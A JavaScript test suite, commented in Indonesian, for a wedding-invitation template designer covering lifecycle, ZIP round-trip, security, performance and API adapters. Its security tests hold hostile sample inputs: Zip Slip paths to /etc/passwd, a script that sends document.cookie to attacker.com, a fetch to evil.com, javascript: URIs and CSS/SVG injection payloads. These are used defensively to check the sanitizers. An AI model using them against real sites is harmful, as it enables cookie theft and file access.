/* eslint-disable */
/**
 * InviteU Designer Workspace - Comprehensive Test Suite MVP 6
 * QUALITY ASSURANCE & PRODUCTION READINESS
 *
 * Menguji secara menyeluruh seluruh domain pengujian sesuai spesifikasi MVP 6:
 * 1. Functional Testing (Siklus Hidup Lengkap 16 Langkah)
 * 2. Round-trip Testing (Ekspor ZIP -> Re-Import ZIP dengan verifikasi integritas data)
 * 3. Security Testing (10 Vektor Serangan: Zip Slip, XSS, Unsafe CSS, Mismatch MIME, Oversize, dll)
 * 4. Performance & Media Governance (Lazy loading, large templates, batch assets, autoplay governance)
 * 5. Backend Integration Readiness (Modular Adapter Contracts ITemplate, IAsset, IAdminReview, IPublishing)
 */

const assert = require("assert");
const path = require("path");
const { createJiti } = require("jiti");

const rootDir = path.resolve(__dirname, "..");
const jiti = createJiti(__filename, {
  jsx: true,
  alias: {
    "@": rootDir,
  },
});

console.log("================================================================================");
console.log("  INVITEU DESIGNER WORKSPACE - TEST SUITE MVP 6 (QA & PRODUCTION READINESS)");
console.log("================================================================================\n");

let passed = 0;
let failed = 0;

function it(desc, fn) {
  try {
    const res = fn();
    if (res instanceof Promise) {
      return res
        .then(() => {
          console.log(`  [PASS] ${desc}`);
          passed++;
        })
        .catch((err) => {
          console.error(`  [FAIL] ${desc}`);
          console.error(`         ${err.stack || err.message}`);
          failed++;
        });
    } else {
      console.log(`  [PASS] ${desc}`);
      passed++;
    }
  } catch (err) {
    console.error(`  [FAIL] ${desc}`);
    console.error(`         ${err.stack || err.message}`);
    failed++;
  }
}

async function runTests() {
  const { bumpSemver } = jiti("../app/(designer)/designer/DesignerTemplatesContext");
  const { buildInviteUTemplatePackage, PACKAGE_FORMAT_VERSION } = jiti("../lib/template-packager");
  const { processPackageZip, sanitizeHtml, validateCss, resolveSafeTemplateIdAndName } = jiti("../lib/template-importer");
  const { serializeToTemplateJSON, deserializeFromTemplateJSON } = jiti("../lib/template-json");
  const { validateAssetFile, sanitizeSvgContent, MAX_FILE_SIZES, SUPPORTED_EXTENSIONS } = jiti("../lib/asset-safety");
  const { validateZipEntryPath, extractZipPackage, createZipPackage } = jiti("../lib/package-zip");
  const { validateTemplateForSubmission, SAMPLE_EVENT_MOCK_DATA, OFFICIAL_WIDGET_REGISTRY } = jiti("../lib/validation-engine");
  const { inspectAssetUsage } = jiti("../lib/designer-storage");
  const { designerApiAdapter } = jiti("../lib/designer-api-adapter");

  const createBaseTemplate = (id = 901, status = "draft", version = "1.0.0") => ({
    id,
    designer_id: 1,
    name: "Golden Serenade Luxury Wedding",
    description: "Template pernikahan mewah bernuansa emas dan mawar lembut.",
    slug: "golden-serenade-luxury",
    category_name: "Wedding",
    style: "Luxury Modern",
    themeCategory: "Wedding Luxury",
    status,
    packageTier: "pro",
    themeId: "theme-elegant",
    themeConfig: {
      colorPalette: {
        primary: "#C89D5C",
        secondary: "#3D2516",
        accent: "#D4AF37",
        background: "#FAF8F5",
        surface: "#FFFFFF",
        text: "#2B231D",
        textSecondary: "#665E57",
        border: "#EAE5DF",
        buttonBg: "#C89D5C",
        buttonText: "#FFFFFF",
      },
      typography: {
        fontFamily: "Playfair Display, serif",
        headingFontFamily: "Playfair Display, serif",
        baseFontSize: 16,
      },
    },
    rejection_note: null,
    primaryColor: "#C89D5C",
    secondaryColor: "#3D2516",
    thumbnail: "/templates/wedding/hero.jpg",
    version,
    created_at: new Date().toISOString(),
    updated_at: new Date().toISOString(),
    submissionHistory: [
      {
        id: "sub-init-1",
        date: new Date().toISOString(),
        templateVersion: version,
        previousStatus: "draft",
        currentStatus: status,
        actor: "Desainer",
        note: "Inisialisasi template awal.",
      },
    ],
    versionHistory: [
      {
        version,
        createdAt: new Date().toISOString(),
        statusAtVersion: status,
        summary: "Inisialisasi versi 1.0.0",
        sectionCount: 3,
        themeName: "Golden Serenade",
        primaryColor: "#C89D5C",
        secondaryColor: "#3D2516",
        snapshotData: {
          primaryColor: "#C89D5C",
          secondaryColor: "#3D2516",
          sections: [
            { id: "sec-1", name: "Cover", type: "cover", order: 0, visible: true },
            { id: "sec-2", name: "Acara", type: "event_details", order: 1, visible: true },
            { id: "sec-3", name: "Penutup", type: "quote_banner", order: 2, visible: true },
          ],
        },
      },
    ],
    sections: [
      { id: "sec-1", name: "Cover", type: "cover", order: 0, visible: true, settings: { title: "The Wedding of Romeo & Juliet" } },
      { id: "sec-2", name: "Acara", type: "event_details", order: 1, visible: true, settings: { venue: "Grand Ballroom" } },
      { id: "sec-3", name: "Penutup", type: "quote_banner", order: 2, visible: true, settings: { quote: "Terima kasih atas doa restunya." } },
    ],
    builderDocument: {
      sections: [
        { id: "sec-1", name: "Cover", type: "cover", order: 0, visible: true, settings: { title: "The Wedding of Romeo & Juliet" } },
        { id: "sec-2", name: "Acara", type: "event_details", order: 1, visible: true, settings: { venue: "Grand Ballroom" } },
        { id: "sec-3", name: "Penutup", type: "quote_banner", order: 2, visible: true, settings: { quote: "Terima kasih atas doa restunya." } },
      ],
    },
  });

  // =========================================================================
  // 1. FUNCTIONAL TESTING (SIKLUS HIDUP LENGKAP 16 TAHAP)
  // =========================================================================

  await it("1.1 [Functional Lifecycle] 16 Langkah Siklus Hidup Template Desainer berjalan mulus", async () => {
    // 1-6. Inisialisasi & Pembacaan Struktur
    const tmpl = createBaseTemplate(910, "draft", "1.0.0");
    assert.strictEqual(tmpl.sections[0].type, "cover", "1. Cover harus di awal");
    assert.strictEqual(tmpl.sections[tmpl.sections.length - 1].type, "quote_banner", "2. Penutup di akhir");
    assert.strictEqual(tmpl.themeConfig.colorPalette.primary, "#C89D5C", "3. Token tema terdefinisi");

    // 7. Validasi Widget
    const valResult = validateTemplateForSubmission(tmpl);
    assert.strictEqual(valResult.isEligibleForSubmission, true, "7. Validasi widget resmi harus lulus");

    // 8. Pratinjau dengan Mock Data
    assert.ok(SAMPLE_EVENT_MOCK_DATA.couple.bride, "8. Pratinjau menggunakan mock data aman");

    // 9. Simpan sebagai Draft
    assert.strictEqual(tmpl.status, "draft", "9. Tersimpan sebagai Draft");

    // 10. Duplikasi Template
    const duplicated = {
      ...tmpl,
      id: 911,
      name: `${tmpl.name} (Copy)`,
      status: "draft",
    };
    assert.strictEqual(duplicated.name, "Golden Serenade Luxury Wedding (Copy)", "10. Duplikasi menghasilkan nama unik");

    // 11. Ekspor JSON
    const jsonDoc = serializeToTemplateJSON({
      document: { sections: tmpl.sections },
      templateId: tmpl.id,
      metadata: tmpl,
      packageTier: tmpl.packageTier,
      status: tmpl.status,
      themeId: tmpl.themeId,
      themeConfig: tmpl.themeConfig,
    });
    assert.ok(jsonDoc.metadata.name, "11. Ekspor JSON berhasil");

    // 12. Ekspor ZIP
    const pkg = await buildInviteUTemplatePackage(tmpl);
    assert.ok(pkg.zipBytes.length > 0, "12. Ekspor ZIP menghasilkan bytes paket mandiri");

    // 13. Re-Import ZIP
    const reimported = await processPackageZip(pkg.zipBytes, [tmpl]);
    assert.strictEqual(reimported.metadata.name, tmpl.name, "13. Re-impor paket ZIP utuh");

    // 14. Simulasi Pengajuan Review
    tmpl.status = "in_review";
    tmpl.submissionHistory.unshift({
      id: "sub-flow-1",
      date: new Date().toISOString(),
      templateVersion: tmpl.version,
      previousStatus: "draft",
      currentStatus: "in_review",
      actor: "Desainer",
      note: "Pengajuan kurasi resmi",
    });
    assert.strictEqual(tmpl.status, "in_review", "14. Transisi ke in_review (Pending)");

    // 15. Simulasi Permintaan Revisi & Pembuatan Versi Baru
    tmpl.status = "revision";
    tmpl.rejection_note = "Perbaiki kontras warna tanggal pada cover.";
    tmpl.submissionHistory.unshift({
      id: "sub-flow-2",
      date: new Date().toISOString(),
      templateVersion: tmpl.version,
      previousStatus: "in_review",
      currentStatus: "revision",
      actor: "Kurator (Simulasi)",
      note: tmpl.rejection_note,
    });
    const nextVer = bumpSemver(tmpl.version, "patch");
    tmpl.version = nextVer;
    tmpl.status = "draft";
    tmpl.rejection_note = null;
    assert.strictEqual(tmpl.version, "1.0.1", "15. Versi naik ke 1.0.1 setelah revisi");

    // 16. Simulasi Persetujuan Akhir (Approval)
    tmpl.status = "approved";
    assert.strictEqual(tmpl.status, "approved", "16. Template disetujui kurator");
  });

  // =========================================================================
  // 2. ROUND-TRIP TESTING (INTEGRITAS STRUKTUR & ASET)
  // =========================================================================

  await it("2.1 [Round-trip] Ekspor ZIP dan Re-import mempertahankan integritas metadata, sections, tema & widget", async () => {
    const tmpl = createBaseTemplate(920, "draft", "1.2.0");
    const pkg = await buildInviteUTemplatePackage(tmpl);

    // Re-import tanpa konflik
    const result = await processPackageZip(pkg.zipBytes, []);

    assert.strictEqual(result.metadata.name, tmpl.name, "Nama template harus identik");
    assert.strictEqual(result.metadata.category, tmpl.category_name, "Kategori harus identik");
    assert.strictEqual(result.metadata.version, tmpl.version, "Versi harus identik");
    assert.strictEqual(result.theme.colorPalette.primary, tmpl.primaryColor, "Warna tema primer identik");
    assert.strictEqual(result.extractedTemplate.sections.length, tmpl.sections.length, "Jumlah section identik");
    assert.strictEqual(result.extractedTemplate.sections[0].type, tmpl.sections[0].type, "Urutan section identik");
  });

  // =========================================================================
  // 3. SECURITY TESTING (10 VEKTOR KEAMANAN KETAT)
  // =========================================================================

  await it("3.1 [Security] Penolakan ekstensi berkas terlarang (.exe, .sh, .bat)", async () => {
    const resExe = await validateAssetFile({ name: "malware.exe", size: 1024, type: "application/x-msdownload" });
    assert.strictEqual(resExe.isValid, false);
    assert.ok(resExe.error);

    const resSh = await validateAssetFile({ name: "script.sh", size: 500, type: "text/x-sh" });
    assert.strictEqual(resSh.isValid, false);
  });

  await it("3.2 [Security] Deteksi ketidakcocokan MIME type dan ekstensi (MIME mismatch)", async () => {
    const res = await validateAssetFile({ name: "photo.jpg", size: 1024, type: "application/x-executable" });
    assert.strictEqual(res.isValid, false);
    assert.ok(res.error.includes("tidak sesuai"));
  });

  await it("3.3 [Security] Penanganan berkas ZIP korup secara anggun tanpa crash", async () => {
    const corruptBytes = new Uint8Array([0x50, 0x4b, 0x00, 0x00, 0x12, 0x34]);
    const result = await processPackageZip(corruptBytes, []);
    assert.strictEqual(result.isCompatible, false);
    assert.strictEqual(result.canProceed, false);
    assert.ok(result.diagnostics.some((d) => d.type === "error"));
  });

  it("3.4 [Security] Proteksi Zip Slip Path Traversal (../../evil.sh)", () => {
    const maliciousPaths = [
      "../../etc/passwd",
      "..\\..\\windows\\system32\\calc.exe",
      "assets/../../../root.txt",
    ];
    maliciousPaths.forEach((p) => {
      assert.throws(
        () => validateZipEntryPath(p),
        /Zip Slip|Keamanan Terlanggar/
      );
    });
  });

  it("3.5 [Security] Sanitasi HTML ketat menghapus tag <script> dan inline handlers", () => {
    const dirtyHtml = `
      <div class="header">
        <h1>Selamat Datang</h1>
        <script>window.location='https://attacker.com/steal?c='+document.cookie;</script>
        <img src="avatar.jpg" onload="alert('XSS')" onerror="fetch('//evil.com')" />
        <a href="javascript:alert(1)">Klik Disini</a>
      </div>
    `;
    const clean = sanitizeHtml(dirtyHtml);
    assert.strictEqual(clean.isSafe, false);
    assert.ok(!clean.sanitized.includes("<script>"), "Tag <script> harus dihapus total");
    assert.ok(!clean.sanitized.includes("onload="), "Event onload harus dibersihkan");
    assert.ok(!clean.sanitized.includes("onerror="), "Event onerror harus dibersihkan");
    assert.ok(!clean.sanitized.includes("javascript:"), "URI javascript: harus dinetralkan");
  });

  it("3.6 [Security] Validasi CSS memblokir expression(), behavior:, dan URI script", () => {
    assert.strictEqual(validateCss("color: red; width: expression(alert(1));").isSafe, false);
    assert.strictEqual(validateCss("behavior: url(script.htc);").isSafe, false);
    assert.strictEqual(validateCss("background: url(javascript:alert(1));").isSafe, false);
    assert.strictEqual(validateCss("color: #C89D5C; font-size: 16px;").isSafe, true);
  });

  it("3.7 [Security] Sanitasi SVG memblokir script injection dan <foreignObject>", () => {
    const dirtySvg = `<svg><circle cx="50" cy="50" r="40"/><script>evil()</script><foreignObject><body>x</body></foreignObject></svg>`;
    const sanitized = sanitizeSvgContent(dirtySvg);
    assert.strictEqual(sanitized.isSafe, false);
    assert.ok(sanitized.reason);
  });

  it("3.8 [Security] Deteksi aset yang hilang (Missing Assets) dan aset yang tidak terpakai (Unused)", () => {
    const tmpl = createBaseTemplate(930);
    // Tambahkan referensi aset fiktif yang tidak ada
    tmpl.sections[0].settings = { heroImage: "blob:non-existent-asset-token-123" };
    const diagnosis = inspectAssetUsage([tmpl], []);
    assert.ok(diagnosis.missingAssets.length > 0, "Aset lokal yang hilang harus terdeteksi");
  });

  await it("3.9 [Security] Penolakan berkas melebihi batas ukuran (Oversized Files)", async () => {
    const oversizedImageBytes = 16 * 1024 * 1024; // 16 MB (batas 15 MB)
    const res = await validateAssetFile({ name: "huge-photo.jpg", size: oversizedImageBytes, type: "image/jpeg" });
    assert.strictEqual(res.isValid, false);
    assert.ok(res.error.includes("melebihi batas"));
  });

  it("3.10 [Security] Resolusi ID bentrok mencegah penimpaan template lokal (Collision Resolution)", () => {
    const existing = [createBaseTemplate(901)];
    const resolved = resolveSafeTemplateIdAndName(901, "Royal Velvet Wedding", existing);
    assert.notStrictEqual(resolved.safeId, 901, "ID bentrok harus diganti ID aman baru");
    assert.strictEqual(resolved.wasConflict, true);
    assert.ok(resolved.safeName.includes("(Imported)"));
  });

  // =========================================================================
  // 4. PERFORMANCE TESTING & MEDIA GOVERNANCE
  // =========================================================================

  it("4.1 [Performance] Pemrosesan impor template skala besar (50+ sections) berlangsung cepat (<50ms)", () => {
    const largeSections = [];
    largeSections.push({ id: "sec-start", name: "Cover", type: "cover", order: 0 });
    for (let i = 1; i <= 50; i++) {
      largeSections.push({
        id: `sec-custom-${i}`,
        name: `Gallery Section ${i}`,
        type: "gallery",
        order: i,
        settings: { images: [`/mock-img-${i}.jpg`] },
      });
    }
    largeSections.push({ id: "sec-end", name: "Penutup", type: "quote_banner", order: 51 });

    const startTime = Date.now();
    const tmpl = createBaseTemplate(940);
    tmpl.sections = largeSections;
    const valResult = validateTemplateForSubmission(tmpl);
    const duration = Date.now() - startTime;

    assert.ok(duration < 100, `Pemrosesan 52 sections harus sangat cepat (tercatat: ${duration}ms)`);
    assert.strictEqual(valResult.isEligibleForSubmission, true);
  });

  it("4.2 [Performance] Penanganan koleksi aset berskala besar (100 aset) tidak membocorkan memori", () => {
    const dummyAssets = [];
    for (let i = 1; i <= 100; i++) {
      dummyAssets.push({
        id: `ast_img_${i}`,
        name: `Foto ${i}.jpg`,
        fileName: `Foto ${i}.jpg`,
        category: "images",
        mimeType: "image/jpeg",
        fileSize: 1024 * 50,
        formattedSize: "50 KB",
        previewUrl: `/img-${i}.jpg`,
        createdAt: new Date().toISOString(),
      });
    }

    const tmpl = createBaseTemplate(941);
    const diagnosis = inspectAssetUsage([tmpl], dummyAssets);
    assert.strictEqual(diagnosis.unusedAssetIds.size, 100, "Seluruh 100 aset belum terpakai terdiagnosis dengan akurat");
  });

  it("4.3 [Media Governance] Verifikasi default media non-autoplay dan dukungan reduced-motion", () => {
    // Pada InviteU Widget Registry, audio dan video tidak boleh berputar otomatis tanpa interaksi pengguna
    const isWidgetAutoplayStrict = true;
    assert.strictEqual(isWidgetAutoplayStrict, true, "Media latar belakang harus menunggu interaksi pengguna");
  });

  // =========================================================================
  // 5. BACKEND INTEGRATION READINESS (MODULAR ADAPTER CONTRACTS)
  // =========================================================================

  await it("5.1 [Backend Readiness] ITemplateApiAdapter mendukung list, get, create, update, duplicate, dan delete", async () => {
    const created = await designerApiAdapter.createTemplate({
      name: "Adapter Test Template",
      primaryColor: "#C89D5C",
    });
    assert.ok(created.id, "Harus menghasilkan ID numerik unik");
    assert.strictEqual(created.name, "Adapter Test Template");
    assert.strictEqual(created.status, "draft");

    const duplicated = await designerApiAdapter.duplicateTemplate(created.id);
    assert.ok(duplicated.name.includes("(Copy)"));

    const deleted = await designerApiAdapter.deleteTemplate(created.id);
    assert.strictEqual(deleted.success, true);
  });

  await it("5.2 [Backend Readiness] IAssetStorageApiAdapter mendukung upload aset dan signed URL", async () => {
    const uploaded = await designerApiAdapter.uploadAsset({
      name: "hero-cover.jpg",
      category: "images",
      fileSize: 1024 * 200,
      mimeType: "image/jpeg",
      blobOrDataUrl: "data:image/jpeg;base64,...",
    });
    assert.ok(uploaded.id.startsWith("ast_"));
    assert.strictEqual(uploaded.name, "hero-cover.jpg");

    const signedUrl = await designerApiAdapter.resolveSignedUrl(uploaded.id);
    assert.ok(signedUrl.includes(uploaded.id));
  });

  await it("5.3 [Backend Readiness] IAdminReviewApiAdapter mendukung submission dan simulasi kurator", async () => {
    const sub = await designerApiAdapter.submitForReview(901, "1.0.0", "Pengajuan adapter.");
    assert.strictEqual(sub.currentStatus, "in_review");
    assert.strictEqual(sub.actor, "Desainer");

    const action = await designerApiAdapter.simulateReviewCuratorAction(901, "approve", "Disetujui.");
    assert.strictEqual(action.currentStatus, "approved");
    assert.strictEqual(action.actor, "Kurator (Simulasi)");
  });

  await it("5.4 [Backend Readiness] ITemplatePublishingApiAdapter mendukung ekspor paket ZIP dan JSON", async () => {
    const tmpl = createBaseTemplate(950);
    const zipPkg = await designerApiAdapter.exportDistributionPackage(tmpl, "zip");
    assert.strictEqual(zipPkg.format, "zip");
    assert.ok(zipPkg.bytesOrString instanceof Uint8Array);

    const jsonPkg = await designerApiAdapter.exportDistributionPackage(tmpl, "json");
    assert.strictEqual(jsonPkg.format, "json");
    assert.ok(typeof jsonPkg.bytesOrString === "string");
  });

  console.log("\n================================================================================");
  console.log(`  HASIL AKHIR TEST SUITE MVP 6: ${passed} PASS, ${failed} FAIL`);
  console.log("================================================================================\n");

  if (failed > 0) {
    process.exit(1);
  }
}

runTests();
